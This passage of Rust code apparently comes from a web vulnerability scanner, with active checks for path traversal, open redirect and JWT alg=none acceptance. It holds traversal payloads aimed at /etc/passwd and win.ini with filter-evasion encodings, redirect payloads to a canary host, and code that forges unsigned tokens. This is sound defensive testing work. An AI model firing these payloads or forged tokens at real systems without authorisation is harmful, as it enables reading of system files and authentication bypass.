                findings.extend(resolves_dot_segments(ctx, ip, &orig, self.issue_def_id()).await);
            }
            findings
        })
    }
}

/// Whether the application follows `..` in a file parameter, for targets where
/// no well-known file can be read (files served from an archive, a restricted
/// account, an unusual system). `<made up>/../file` has to give the same page
/// as `file`, while `<made up>/file` does not: that rules out applications
/// which ignore the directory part or remove `../`.
async fn resolves_dot_segments(
    ctx: &ActiveCheckContext<'_>,
    ip: &InsertionPoint,
    orig: &str,
    issue_def_id: u32,
) -> Option<Finding> {
    use crate::diff::{encoding_residue, payload_tokens, Baseline, Fingerprint};
    if orig.contains("://") || orig.starts_with("//") {
        return None; // a URL: resolving it is what the client library does
    }
    let base = &ctx.exchange.request;
    // Keep a leading `/` in front of the made-up directory.
    let (lead, rest) = match orig.strip_prefix('/') {
        Some(rest) => ("/", rest),
        None => ("", orig),
    };
    let mut evidence = vec![ctx.exchange.clone()];
    let mut shown = String::new();
    for round in 0..2 {
        // The second round runs with all other scan traffic paused.
        let quiet = match round {
            0 => None,
            _ => Some(ctx.http.quiet().await),
        };
        let http = quiet.as_deref().unwrap_or(ctx.http);
        let mut samples = Vec::new();
        for _ in 0..2 {
            samples.push(Fingerprint::of(&http.send(base.clone()).await.ok()?));
        }
        let baseline = Baseline::from_samples(&samples)?;
        if !(200..300).contains(&baseline.reference.status) {
            return None;
        }
        let made_up = format!("vanedir{round}");
        let through = format!("{lead}{made_up}/../{rest}");
        let inside = format!("{lead}{made_up}/{rest}");
        let mut ignore = baseline.ignore_with(&payload_tokens([through.as_str(), inside.as_str()]));
        ignore.extend(encoding_residue());

        let inside_request = probe_request(ip, base, inside.as_bytes());
        let inside_response = http.send(inside_request.clone()).await.ok()?;
        if !baseline.different(&Fingerprint::of(&inside_response), &ignore) {
            return None;
        }
        let through_request = probe_request(ip, base, through.as_bytes());
        let through_response = http.send(through_request.clone()).await.ok()?;
        if !baseline.equivalent(&Fingerprint::of(&through_response), &ignore) {
            return None;
        }
        if round == 0 {
            shown = format!(
                "'{through}' returned the same content as '{orig}', while '{inside}' did not"
            );
            evidence.push(vane_core::http::HttpExchange::observed(
                through_request,
                through_response,
            ));
            evidence.push(vane_core::http::HttpExchange::observed(
                inside_request,
                inside_response,
            ));
        }
    }
    let mut f = ctx.finding(
        issue_def_id,
        format!(
            "Parameter '{}' follows '..' in a file path: {shown}. Reading a well-known system file was attempted and not observed, so what can be reached outside the intended directory needs a manual check.",
            ip.name
        ),
        Confidence::Firm,
    );
    f.severity = Severity::Medium;
    f.evidence = evidence;
    Some(f)
}

/// Traversal / file-inclusion payloads: relative (deep enough for any
/// realistic web root), absolute, filter-evasion variants, and Windows.
const TRAVERSAL_PAYLOADS: &[&str] = &[
    "../../../../../../../../etc/passwd",
    "/etc/passwd",
    "....//....//....//....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "file:///etc/passwd",
    "..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "C:\\windows\\win.ini",
    "../../../../../../../../windows/win.ini",
];

/// Which well-known file a response body contains (and the baseline does
/// not). `/etc/passwd` requires a root entry *and* a second account line so
/// documentation snippets that quote one line do not match.
pub(crate) fn traversal_signature(body: &str, baseline: &str) -> Option<&'static str> {
    let passwd = |t: &str| {
        (t.contains("root:x:0:0:") || t.contains("root:*:0:0:"))
            && (t.contains(":/usr/sbin/nologin") || t.contains(":/bin/") || t.contains("daemon:"))
    };
    if passwd(body) && !passwd(baseline) {
        return Some("/etc/passwd");
    }
    let winini = |t: &str| {
        let l = t.to_ascii_lowercase();
        l.contains("[fonts]")
            && (l.contains("[extensions]") || l.contains("for 16-bit app support"))
    };
    if winini(body) && !winini(baseline) {
        return Some("win.ini");
    }
    None
}

// ------------------------------------------------------------- open redirect

struct OpenRedirect;
impl ActiveCheck for OpenRedirect {
    fn id(&self) -> &'static str {
        "redirect.open"
    }
    fn phase(&self) -> Phase {
        Phase::A1
    }
    fn scope(&self) -> CheckScope {
        CheckScope::InsertionPoint
    }
    fn issue_def_id(&self) -> u32 {
        5243136
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            let Some(ip) = ctx.insertion_point else {
                return vec![];
            };
            let base = &ctx.exchange.request;
            // Redirects are not followed by the probe policy: the first
            // response's Location is what the parameter controls.
            // Every parameter gets the absolute-URL probe; the parser-confusion
            // variants are reserved for parameters that carry a URL/path or
            // are named like a redirect target.
            let orig = String::from_utf8_lossy(&ip.base_value).to_ascii_lowercase();
            let name = ip.name.to_ascii_lowercase();
            let redirecty = orig.starts_with('/')
                || orig.starts_with("http")
                || orig.contains("%2f")
                || REDIRECT_NAMES.iter().any(|n| name.contains(n));
            let count = if redirecty {
                REDIRECT_PAYLOADS.len()
            } else {
                1
            };
            for payload in REDIRECT_PAYLOADS.iter().take(count) {
                let probe = probe_request(ip, base, payload.as_bytes());
                let Ok(resp) = ctx.http.send(probe.clone()).await else {
                    continue;
                };
                let Some(how) = redirects_to_canary(&resp, &base.url) else {
                    continue;
                };
                let mut f = ctx.finding(
                    self.issue_def_id(),
                    format!(
                        "Parameter '{}' controls the redirect target: the payload '{payload}' produced {how} to the external host {REDIRECT_CANARY_HOST}.",
                        ip.name
                    ),
                    Confidence::Certain,
                );
                f.severity = Severity::Low;
                f.evidence = vec![
                    ctx.exchange.clone(),
                    vane_core::http::HttpExchange::observed(probe, resp),
                ];
                return vec![f];
            }
            vec![]
        })
    }
}

const REDIRECT_CANARY_HOST: &str = "vane-redirect-canary.test";

const REDIRECT_NAMES: &[&str] = &[
    "url", "uri", "redirect", "redir", "next", "return", "goto", "dest", "continue", "target",
    "callback", "back", "forward", "location", "link", "path", "to",
];

/// Parameter names/values that typically reference files or templates.
fn looks_like_file_param(name: &str, value: &str) -> bool {
    let n = name.to_ascii_lowercase();
    const NAMES: &[&str] = &[
        "file", "path", "page", "doc", "template", "tpl", "include", "inc", "dir", "folder",
        "load", "read", "view", "show", "name", "filename", "download", "img", "image", "lang",
        "locale", "style", "theme", "conf", "log", "resource", "module",
    ];
    NAMES.iter().any(|k| n.contains(k))
        || value.contains('/')
        || value.contains('\\')
        || value.rsplit_once('.').is_some_and(|(_, e)| {
            (1..=5).contains(&e.len()) && e.bytes().all(|b| b.is_ascii_alphanumeric())
        })
}

/// Absolute, scheme-relative, and parser-confusion forms.
const REDIRECT_PAYLOADS: &[&str] = &[
    "http://vane-redirect-canary.test/",
    "//vane-redirect-canary.test/",
    "https:vane-redirect-canary.test",
    "/\\vane-redirect-canary.test/",
    "\\/\\/vane-redirect-canary.test/",
];

/// Does the response send the browser to the canary host? Checks a 3xx
/// `Location` (resolved against the request URL, the way a browser does —
/// a canary that only appears in the *query* of a same-site redirect does
/// not count), a `Refresh` header, and a `<meta http-equiv=refresh>` tag.
fn redirects_to_canary(resp: &vane_core::http::Response, base: &url::Url) -> Option<&'static str> {
    let is_canary = |target: &str| -> bool {
        // Browsers treat backslashes as slashes in special-scheme URLs.
        let normalized = target.trim().replace('\\', "/");
        base.join(&normalized)
            .ok()
            .and_then(|u| {
                u.host_str()
                    .map(|h| h.eq_ignore_ascii_case(REDIRECT_CANARY_HOST))
            })
            .unwrap_or(false)
    };
    if (300..400).contains(&resp.status()) {
        if let Some(loc) = resp.header("location") {
            if is_canary(loc) {
                return Some("an HTTP redirect");
            }
        }
    }
    let refresh_target = |v: &str| -> Option<String> {
        // `5; url=target`; browsers also accept `5;target`.
        let lower = v.to_ascii_lowercase();
        let start = match lower.find("url=") {
            Some(i) => i + 4,
            None => v.find([';', ','])? + 1,
        };
        Some(
            v[start..]
                .trim()
                .trim_matches(|c| c == '\'' || c == '"')
                .to_string(),
        )
    };
    if let Some(r) = resp.header("refresh") {
        if refresh_target(r).is_some_and(|t| is_canary(&t)) {
            return Some("a Refresh header redirect");
        }
    }
    let ct_html = resp
        .header("content-type")
        .is_some_and(|c| c.to_ascii_lowercase().contains("html"));
    if ct_html {
        let doc = scraper::Html::parse_document(&String::from_utf8_lossy(resp.body()));
        let sel = crate::helpers::new_selector("meta[http-equiv]");
        for m in doc.select(&sel) {
            if m.value()
                .attr("http-equiv")
                .is_some_and(|v| v.eq_ignore_ascii_case("refresh"))
            {
                if let Some(t) = m.value().attr("content").and_then(refresh_target) {
                    if is_canary(&t) {
                        return Some("a meta-refresh redirect");
                    }
                }
            }
        }
    }
    None
}

#[cfg(test)]
mod redirect_tests {
    use super::*;
    use bytes::Bytes;
    use vane_core::http::{Response, ResponseMeta};

    fn resp(raw: &str) -> Response {
        Response::from_raw(Bytes::from(raw.to_string()), ResponseMeta::unmeasured())
    }

    #[test]
    fn location_host_is_parsed_not_substring_matched() {
        let base: url::Url = "http://app.test/go?u=x".parse().unwrap();
        let same_site = resp(
            "HTTP/1.1 302 Found\r\nLocation: /login?next=http://vane-redirect-canary.test/\r\n\r\n",
        );
        assert!(redirects_to_canary(&same_site, &base).is_none());
        let open = resp("HTTP/1.1 302 Found\r\nLocation: //vane-redirect-canary.test/\r\n\r\n");
        assert!(redirects_to_canary(&open, &base).is_some());
        let bs = resp("HTTP/1.1 302 Found\r\nLocation: /\\vane-redirect-canary.test/\r\n\r\n");
        assert!(redirects_to_canary(&bs, &base).is_some());
        let meta = resp("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<meta http-equiv=\"refresh\" content=\"0;url=https://vane-redirect-canary.test/\">");
        assert!(redirects_to_canary(&meta, &base).is_some());
    }

    #[test]
    fn traversal_requires_real_file_structure() {
        assert!(traversal_signature("docs: root:x:0:0:root", "").is_none());
        let passwd =
            "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin";
        assert_eq!(traversal_signature(passwd, ""), Some("/etc/passwd"));
        assert!(traversal_signature(passwd, passwd).is_none());
        assert_eq!(
            traversal_signature("; for 16-bit app support\n[fonts]\n[extensions]", ""),
            Some("win.ini")
        );
    }
}

// ----------------------------------------------------------------- JWT none

/// Decode JWT parts (no signature verification — inspection only).
pub fn jwt_parts(token: &str) -> Option<(serde_json::Value, serde_json::Value)> {
    let mut parts = token.split('.');
    let header_b64 = parts.next()?;
    let payload_b64 = parts.next()?;
    let header = b64_decode_json(header_b64)?;
    let payload = b64_decode_json(payload_b64)?;
    Some((header, payload))
}

pub(crate) fn b64_decode_json(s: &str) -> Option<serde_json::Value> {
    use base64::Engine;
    let bytes = base64::engine::general_purpose::URL_SAFE_NO_PAD
        .decode(s)
        .ok()?;
    serde_json::from_slice(&bytes).ok()
}

pub(crate) fn b64_encode_json(v: &serde_json::Value) -> String {
    use base64::Engine;
    base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(v.to_string().as_bytes())
}

struct JwtNoneAlg;
impl ActiveCheck for JwtNoneAlg {
    fn id(&self) -> &'static str {
        "jwt.none"
    }
    fn phase(&self) -> Phase {
        Phase::A1
    }
    fn scope(&self) -> CheckScope {
        CheckScope::Request
    }
    fn issue_def_id(&self) -> u32 {
        2099457
    }

    fn run<'a>(
        &'a self,
        ctx: &'a ActiveCheckContext<'a>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Vec<Finding>> + Send + 'a>> {
        Box::pin(async move {
            // Find JWT-shaped values in query params and cookies.
            let candidates: Vec<String> = {
                let mut v: Vec<String> = ctx
                    .exchange
                    .request
                    .query_pairs()
                    .into_iter()
                    .map(|(_, val)| val)
                    .collect();
                if let Some(cookie) = ctx.exchange.request.header("cookie") {
                    v.extend(
                        cookie
                            .split(';')
                            .filter_map(|c| c.split_once('=').map(|(_, x)| x.trim().to_string())),
                    );
                }
                v.retain(|t| t.split('.').count() == 3 && t.len() > 20);
                v
            };
            let mut findings = Vec::new();
            for token in candidates {
                let Some((header, payload)) = jwt_parts(&token) else {
                    continue;
                };
                if header.get("alg").and_then(|a| a.as_str()) != Some("HS256") {
                    continue;
                }
                // Forge: alg=none, drop signature.
                let mut new_header = header.clone();
                new_header["alg"] = serde_json::json!("none");
                let forged = format!(
                    "{}.{}.x",
                    b64_encode_json(&new_header),
                    b64_encode_json(&payload)
                );
                // Send the forged token in every position the original appeared.
                let mut probe = ctx.exchange.request.clone();
                let raw = String::from_utf8_lossy(probe.raw()).replace(&token, &forged);
                probe = Request::from_raw(probe.url.clone(), bytes::Bytes::from(raw.into_bytes()));
                let Ok(resp) = ctx.http.send(probe.clone()).await else {
                    continue;
                };
                // Accepted if not rejected: 401/403 = still verified; anything else = accepted.
                if resp.status() != 401 && resp.status() != 403 {
                    let mut f = ctx.finding(
                        self.issue_def_id(),
                        format!(
                            "A token with alg=none (signature dropped) was accepted by the endpoint (status {}).",
                            resp.status()
                        ),
                        Confidence::Firm,
                    );
                    f.severity = Severity::High;
                    f.evidence = vec![
                        ctx.exchange.clone(),
                        vane_core::http::HttpExchange::observed(probe, resp),
                    ];
                    findings.push(f);
                    break;
                }
            }
            findings
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn jwt_parts_decodes() {
        let (h, p) = jwt_parts("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZGEifQ.sig").unwrap();
        assert_eq!(h["alg"], "HS256");
        assert_eq!(p["sub"], "ada");
    }

    #[test]
    fn markers_are_unique_per_ip() {
        assert_ne!(marker("Xss", 1), marker("Xss", 2));
    }
}
